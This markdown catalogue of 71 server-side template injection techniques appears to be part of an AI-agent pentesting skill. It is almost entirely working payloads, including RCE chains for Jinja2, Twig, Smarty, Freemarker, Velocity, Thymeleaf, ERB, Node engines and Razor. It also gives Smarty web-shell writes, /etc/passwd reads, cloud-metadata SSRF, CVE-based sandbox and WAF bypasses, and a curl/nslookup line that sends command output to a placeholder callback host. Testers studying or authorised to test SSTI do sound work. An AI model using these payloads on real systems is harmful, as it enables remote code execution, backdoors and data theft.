# SSTI Technique Catalog (65+)

The core of this skill. Each entry (`▸`) is a distinct technique: **concrete payload +
engine + when to use it.** Grouped A–I by detection / language / goal. Foundation is
PortSwigger; advanced entries draw on [James Kettle's research](https://portswigger.net/research/server-side-template-injection),
[YesWeHack "RCE everywhere" (2025)](https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation),
[Intigriti's SSTI guide](https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-server-side-template-injection-ssti),
HackTricks, PayloadsAllTheThings, and recent CVEs. Replace `id`/`whoami` with a scoped
command and use `‹YOUR-OOB-HOST›` for callbacks in client work.

> **Count check:** §A 8 · §B 12 · §C 9 · §D 11 · §E 4 · §F 8 · §G 5 · §H 8 · §I 6 =
> **71** distinct techniques. Identify the engine (`01`) first, then jump to its section.

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## §A — Detection & identification

**▸ A1. Polyglot probe.** One value that triggers every delimiter; read raw output for `49`.
```
aaa${7*7}bbb{{7*7}}ccc<%=7*7%>ddd#{7*7}eee*{7*7}fff@(7*7)ggg~{}hhh
```

**▸ A2. Jinja2-vs-Twig coercion.** The single most useful fingerprint.
```
{{7*'7'}}        →  7777777 = Jinja2 (Python) ;  49 = Twig (PHP)
```

**▸ A3. `${ }` family split.** Distinguishes Freemarker/Velocity/Mako/Thymeleaf/Smarty.
```
${7*7}           →  49 in all ;  then <#assign x=1>${x} (Freemarker) vs #set($x=1)$x (Velocity)
```

**▸ A4. ERB/EJS vs Pug/Slim vs Razor.**
```
<%= 7*7 %> → 49 (ERB/EJS)    #{7*7} → 49 (Pug/Slim/Haml)    @(7*7) → 49 (Razor)
```

**▸ A5. Code-context breakout probe.** When bare probes render literally — break the string first.
```
‹value›}}{{7*7}}      ‹value›'}}{{7*7}}      ‹value›%><%=7*7%>      ‹value›"]}${7*7}
```

**▸ A6. Smarty single-brace + comment strip.** Smarty uses `{ }`, not `{{ }}`.
```
{$smarty.version}        {math equation="7*7"}        a{*comment*}b  → ab
```

**▸ A7. Error-leak fingerprint.** Unterminated/invalid token to surface the engine in a trace.
```
{{      ${      {{7/0}}      {{''.__class__}}      → stack/ class name reveals engine
```

**▸ A8. No-math engines confirm.** Handlebars/Go/Django don't do arithmetic.
```
Go: {{.}} / {{printf "%d" 1337}}→1337   Django: {{7|add:7}}→14   Handlebars: {{this}} works, math doesn't
```

---

## §B — Jinja2 / Python (Flask, Mako, Tornado)

Full detail in `04-jinja2-python.md`. Flask's default env is **not** sandboxed.

**▸ B1. Object-traversal subclasses (canonical).** Walk to `object`, list subclasses, pick Popen.
```
{{''.__class__.__mro__[1].__subclasses__()}}                      # enumerate, find index of Popen/os._wrap_close
{{''.__class__.__mro__[1].__subclasses__()[‹N›]('id',shell=True,stdout=-1).communicate()}}
```

**▸ B2. `lipsum` global → os.** Shortest reliable Flask RCE; `lipsum.__globals__` holds `os`.
```
{{lipsum.__globals__['os'].popen('id').read()}}        ★
```

**▸ B3. `cycler` / `joiner` / `namespace` gadget.** Built-in globals whose `__init__.__globals__` reach `os`.
```
{{cycler.__init__.__globals__.os.popen('id').read()}}
```

**▸ B4. `request` application globals (Flask).** Reach builtins via the request object.
```
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
```

**▸ B5. `config.__class__` globals.** `config` exposes a class whose init globals have `os`.
```
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

**▸ B6. `get_flashed_messages` / `url_for` globals.** Any Flask-registered global works as the pivot.
```
{{get_flashed_messages.__globals__['__builtins__'].__import__('os').popen('id').read()}}
```

**▸ B7. `|attr` filter to dodge attribute filters/encoders.** Access dunders as strings.
```
{{ ()|attr('__class__')|attr('__base__')|attr('__subclasses__')() }}
{{ (lipsum|attr('\x5f\x5fglobals\x5f\x5f'))['os'].popen('id').read() }}
```

**▸ B8. Subscript instead of dot.** When `.` is filtered, use `['...']`.
```
{{''['__class__']['__mro__'][1]['__subclasses__']()}}
{{request['application']['__globals__']['__builtins__']['__import__']('os')['popen']('id')['read']()}}
```

**▸ B9. `{% %}`-only RCE (no `{{ }}`).** When `{{` is blocked, print from a statement.
```
{% print(lipsum.__globals__['os'].popen('id').read()) %}
{% if ''.__class__.__mro__[1].__subclasses__() %}...{% endif %}   # boolean oracle
```

**▸ B10. `chr`/char-code string build (no quotes).** Defeat quote filters (Kettle's technique).
```
{{self._TemplateReference__context.cycler.__init__.__globals__.os.popen(
   self.__init__.__globals__.__str__()[‹a›:‹b›]).read()}}         # slice a literal out of a repr
```

**▸ B11. Mako arbitrary Python.** Mako runs Python directly — no traversal needed.
```
<%import os%>${os.popen('id').read()}
${self.module.cache.util.os.popen('id').read()}
${__import__('os').popen('id').read()}
```

**▸ B12. Tornado import + config leak.** Tornado allows `{% import %}`; leak handler settings.
```
{% import os %}{{ os.popen('id').read() }}
{{ handler.settings }}            # dumps cookie_secret and app config
```

---

## §C — PHP (Twig, Smarty, Blade)

**▸ C1. Twig ≤1.x `_self.env` callback.** Register a PHP function as a filter, then call it.
```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}     ★
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```

**▸ C2. Twig 2.x/3.x `filter`/`map`/`sort`/`reduce`.** Pass a PHP callable as the callback.
```
{{['id']|map('system')|join}}        {{['id']|filter('system')}}
{{['id',0]|sort('passthru')}}        {{['id']|reduce('system','')}}        ★ most reliable on modern Twig
```

**▸ C3. Twig `call_user_func` / class access.** Works from Twig 1.41/2.10/3.0.
```
{{['id']|map('passthru')}}           {{ "id"|filter("system") }}
```

**▸ C4. Twig sandboxed → `displayBlock` method call.** Invoke a method on a passed object.
```
{{_self.displayBlock("‹blk›",[],{"‹blk›":[‹userObject›,"‹vulnerableMethod›"]})}}
```

**▸ C5. Smarty `{php}` / `{system}` (unsandboxed).** Direct PHP or shell.
```
{php}echo `id`;{/php}         {system('id')}         {if phpinfo()}{/if}
```

**▸ C6. Smarty sandboxed static-method file read.** Reach a stream/file API via `self::`.
```
{self::getStreamVariable("file:///etc/passwd")}
```

**▸ C7. Smarty sandboxed file write (web-shell).** Write a PHP backdoor.
```
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']);?>",self::clearConfig())}
```

**▸ C8. Blade `@php` / raw directive.** Only when the app renders user input as a Blade string.
```
@php system('id'); @endphp          {!! system('id') !!}        # via Blade::render($input)
```

**▸ C9. Twig quote-less char build.** Build the command from engine data when quotes are filtered.
```
{%block U%}id000passthru{%endblock%}{%set x=block(_charset|first)|split(000)%}{{[x|first]|map(x|last)|join}}
```

---

## §D — Java / JVM (Freemarker, Velocity, Thymeleaf, SpringEL, Groovy)

Full detail in `05-java-engines.md`.

**▸ D1. Freemarker `Execute` builtin.** The classic `?new()` gadget.
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
${"freemarker.template.utility.Execute"?new()("id")}                   ★
```

**▸ D2. Freemarker `ObjectConstructor` → ProcessBuilder.** Build any object, then run a process.
```
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
${oc("java.lang.ProcessBuilder",["id"]).start()}
```

**▸ D3. Freemarker `?api` bypass.** Reach restricted methods when direct access is blocked.
```
${object?api.class.protectionDomain.codeSource.location}           # pivot via ?api to class internals
```

**▸ D4. Velocity ClassTool `$class.inspect`.** Reach `Runtime` and exec.
```
#set($x=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))$x.waitFor()
$class.inspect("java.lang.Runtime").type.getRuntime().exec("sleep 5").waitFor()   # time-confirm
```

**▸ D5. Velocity full read-back loop.** Exec and stream stdout back into output.
```
#set($s=$class.inspect("java.lang.String").type)
#set($p=$class.inspect("java.lang.Runtime").type.getRuntime().exec("id"))
#set($i=$p.getInputStream())#foreach($b in [1..$i.available()])$s.valueOf($i.read())#end
```

**▸ D6. Thymeleaf SpringEL inline.** `[[ ]]` / `[( )]` evaluates SpringEL server-side.
```
[[${T(java.lang.Runtime).getRuntime().exec("id")}]]
```

**▸ D7. Thymeleaf expression preprocessing `__${...}__`.** Runs even in restricted spots; URL-encode in links.
```
__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).next()}__::.x
```

**▸ D8. Thymeleaf fragment selector.** Abuse `~{...}` / fragment expressions to evaluate EL.
```
~{__${T(java.lang.Runtime).getRuntime().exec("id")}__}
```

**▸ D9. SpringEL `T(...)` static reach.** Any Spring EL sink (headers, params bound to EL).
```
#{T(java.lang.Runtime).getRuntime().exec('id')}
${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(new String[]{"id"}).getInputStream())}
```

**▸ D10. SpringEL `new ProcessBuilder`.** When `T()` is filtered but `new` is allowed.
```
new java.lang.ProcessBuilder({'id'}).start()
```

**▸ D11. Groovy `.execute()`.** GString/GroovyTemplate runs full Groovy.
```
${"id".execute().text}        ${new ProcessBuilder(['id']).start().text}
${x=new String();for(i in[105,100]){x+=((char)i).toString()};x.execute().text}   # no-quote variant
```

---

## §E — Ruby (ERB, Slim, Haml)

**▸ E1. ERB backtick / `%x`.** Fastest Ruby RCE.
```
<%= `id` %>        <%= %x(id) %>
```

**▸ E2. ERB `system` / `IO.popen`.** When backticks are filtered.
```
<%= system('id') %>        <%= IO.popen('id').read %>        <%= Kernel.open('|id').read %>
```

**▸ E3. Slim embedded code.** `#{}` interpolation or `=`/`-` code lines.
```
#{`id`}        ruby: = `id`
```

**▸ E4. Haml interpolation / code.** Same Ruby primitives in Haml syntax.
```
#{`id`}        = `id`        != `id`
```

---

## §F — JavaScript / Node (Handlebars, Pug, EJS, Nunjucks, doT, Lodash)

**▸ F1. Nunjucks `range.constructor`.** Reach `Function`, require `child_process`.
```
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}   ★
```

**▸ F2. Pug/Jade process require.** Buffered/unbuffered code to `child_process`.
```
#{global.process.mainModule.require('child_process').execSync('id')}
- var x = global.process.mainModule.require('child_process').execSync('id')
```

**▸ F3. EJS inline JS.** Direct `require` of `child_process`.
```
<%= global.process.mainModule.require('child_process').execSync('id') %>
```

**▸ F4. EJS render-options injection (CVE-2022-29078).** Poison `outputFunctionName`/`escapeFunction`/`client`.
```
settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('id');x
```

**▸ F5. Handlebars constructor/lookup chain.** No math; climb to `Function` via helpers.
```
{{#with "constructor" as |c|}}{{#with (lookup this c) as |fn|}}...{{/with}}{{/with}}   # see 06 for full chain
```

**▸ F6. doT `{{= }}` expression eval.** doT compiles the expression as JS.
```
{{=global.process.mainModule.require('child_process').execSync('id')}}
```

**▸ F7. Lodash `_.template`.** ERB-style delimiters run JS.
```
<%= global.process.mainModule.require('child_process').execSync('id') %>
```

**▸ F8. Generic JS `constructor.constructor`.** The universal Node pivot to `Function`.
```
{{''.constructor.constructor('return process.mainModule.require("child_process").execSync("id")')()}}
```

---

## §G — Go & .NET

**▸ G1. Go struct/field leak.** Dump everything the handler passed to the template.
```
{{.}}        {{printf "%+v" .}}        {{.Secret}}  {{.User.Password}}
```

**▸ G2. Go method invocation (gadget RCE).** Call a reachable command-running method.
```
{{.System "id"}}        {{call .Exec "id"}}        # only if such a method is on the passed object
```

**▸ G3. Go `html/template` XSS note.** `text/template` reflects raw → XSS; `html/template` escapes.
```
{{.}}  with input <script>…</script>  → executes under text/template (not html/template)
```

**▸ G4. Razor inline C#.** Arbitrary C# when you control the Razor string.
```
@(7*7)        @{ System.Diagnostics.Process.Start("cmd","/c id"); }
```

**▸ G5. Razor no-quote char build.** Build the command from an int[] when quotes are filtered.
```
@{string x=null;int[]l={105,100};foreach(int c in l){x+=((char)c).ToString();}}@System.Diagnostics.Process.Start(x)
```

---

## §H — Sandbox / filter / WAF bypass primitives

Full detail in `07-waf-sandbox-bypass.md`.

**▸ H1. Jinja2 `|attr` + hex-escaped dunders.** Beat `_`/`.`/keyword filters.
```
{{()|attr('\x5f\x5fclass\x5f\x5f')}}        {{request|attr('application')}}
```

**▸ H2. Jinja2 `str.format` sandbox escape (CVE-2024-56326 / CVE-2025-27516).** `|attr('format')` dodges the check.
```
{{ ("{0.__class__}"|attr('format'))(42) }}      # on SandboxedEnvironment < 3.1.5/3.1.6
```
[CVE-2025-27516](https://advisories.gitlab.com/pypi/jinja2/CVE-2025-27516/) · [CVE-2024-56326](https://www.sentinelone.com/vulnerability-database/cve-2024-56326/)

**▸ H3. `request.args`/`cookies` keyword smuggling (Jinja2).** Put banned words in a param you control.
```
{{request|attr(request.args.f)}}&f=__globals__           # 'os','popen' arrive via other params too
```

**▸ H4. Char-code string construction (quote filter).** Build strings with `chr`/`(char)`/`lower_abc`.
```
Jinja2: {{(()|attr(dict(a=1)|list|first~...))}}   Freemarker: ${27?lower_abc}→aa   Groovy: ((char)105)
```

**▸ H5. Comment/whitespace token-splitting.** Break WAF keyword matches.
```
Groovy: "id".execu/**/te()      Jinja2: {{''.__cla ss__}}(no) → use concat: ''['__cla'+'ss__']
```

**▸ H6. Concatenation to rebuild keywords.** `'po'+'pen'`, `~` in Twig, `+` in JS.
```
{{lipsum['__glo'+'bals__']['o'+'s']['pop'+'en']('id')['read']()}}
```

**▸ H7. URL/Unicode/double-encoding.** Slip delimiters past a decoding WAF.
```
%7b%7b7*7%7d%7d   __$%7b...%7d__   ${7*7}
```

**▸ H8. Twig sandbox bypass via allowed filters (CVE-2025-66294 class).** Chain permitted filters to a callable.
```
{{['id']|filter('system')}}   # when 'filter' remains whitelisted in a custom sandbox (Grav-style)
```
[Rapid7 — Grav Twig sandbox bypass RCE](https://www.rapid7.com/db/modules/exploit/multi/http/grav_twig_ssti_sandbox_bypass_rce/)

---

## §I — Blind / OOB / file / SSRF primitives

Full detail in `08-blind-and-oob.md` and `09-exploitation-and-impact.md`.

**▸ I1. Time-based blind oracle.** Prove execution with a measurable delay.
```
Jinja2: {{lipsum.__globals__.os.popen('sleep 10').read()}}   Velocity: ...exec("sleep 10").waitFor()
```

**▸ I2. OOB DNS/HTTP callback.** Exfil proof to your host when there is no output.
```
{{lipsum.__globals__.os.popen('curl ‹YOUR-OOB-HOST›/`id`').read()}}    nslookup `whoami`.‹YOUR-OOB-HOST›
```

**▸ I3. Arbitrary file read.** Native engine primitives before resorting to shell.
```
Jinja2: {{get_flashed_messages.__globals__.__builtins__.open('/etc/passwd').read()}}
Freemarker: <#assign f="freemarker.template.utility.Execute"?new()>${f("cat /etc/passwd")}
```

**▸ I4. Arbitrary file write (persistence).** Drop a web-shell / key where the app serves it.
```
Smarty: {Smarty_Internal_Write_File::writeFile(...)}   Jinja2: ...open('/var/www/html/s.php','w').write('<?php ...')
```

**▸ I5. Config / secret dump (pre-RCE value).** Often enough for a finding on its own.
```
Flask: {{config}}  {{config.items()}}   Tornado: {{handler.settings}}   Spring: ${@environment.getProperty('...')}
```

**▸ I6. SSRF / internal fetch via engine.** Use the engine's HTTP/include to hit internal hosts.
```
Freemarker: <#include "http://169.254.169.254/latest/meta-data/">   Twig: {{source('http://‹internal›/')}}
```

---

## Choosing fast

- Unknown engine? → §A, then `01-detection-and-identification.md`.
- Jinja2/Python? → §B + `04`. PHP? → §C. Java? → §D + `05`. Ruby? → §E. Node? → §F. Go/.NET? → §G.
- Sandbox or filter in the way? → §H + `07` (and check the engine **version** against CVEs).
- No output? → §I + `08`. Escalating a confirmed eval? → `09`.
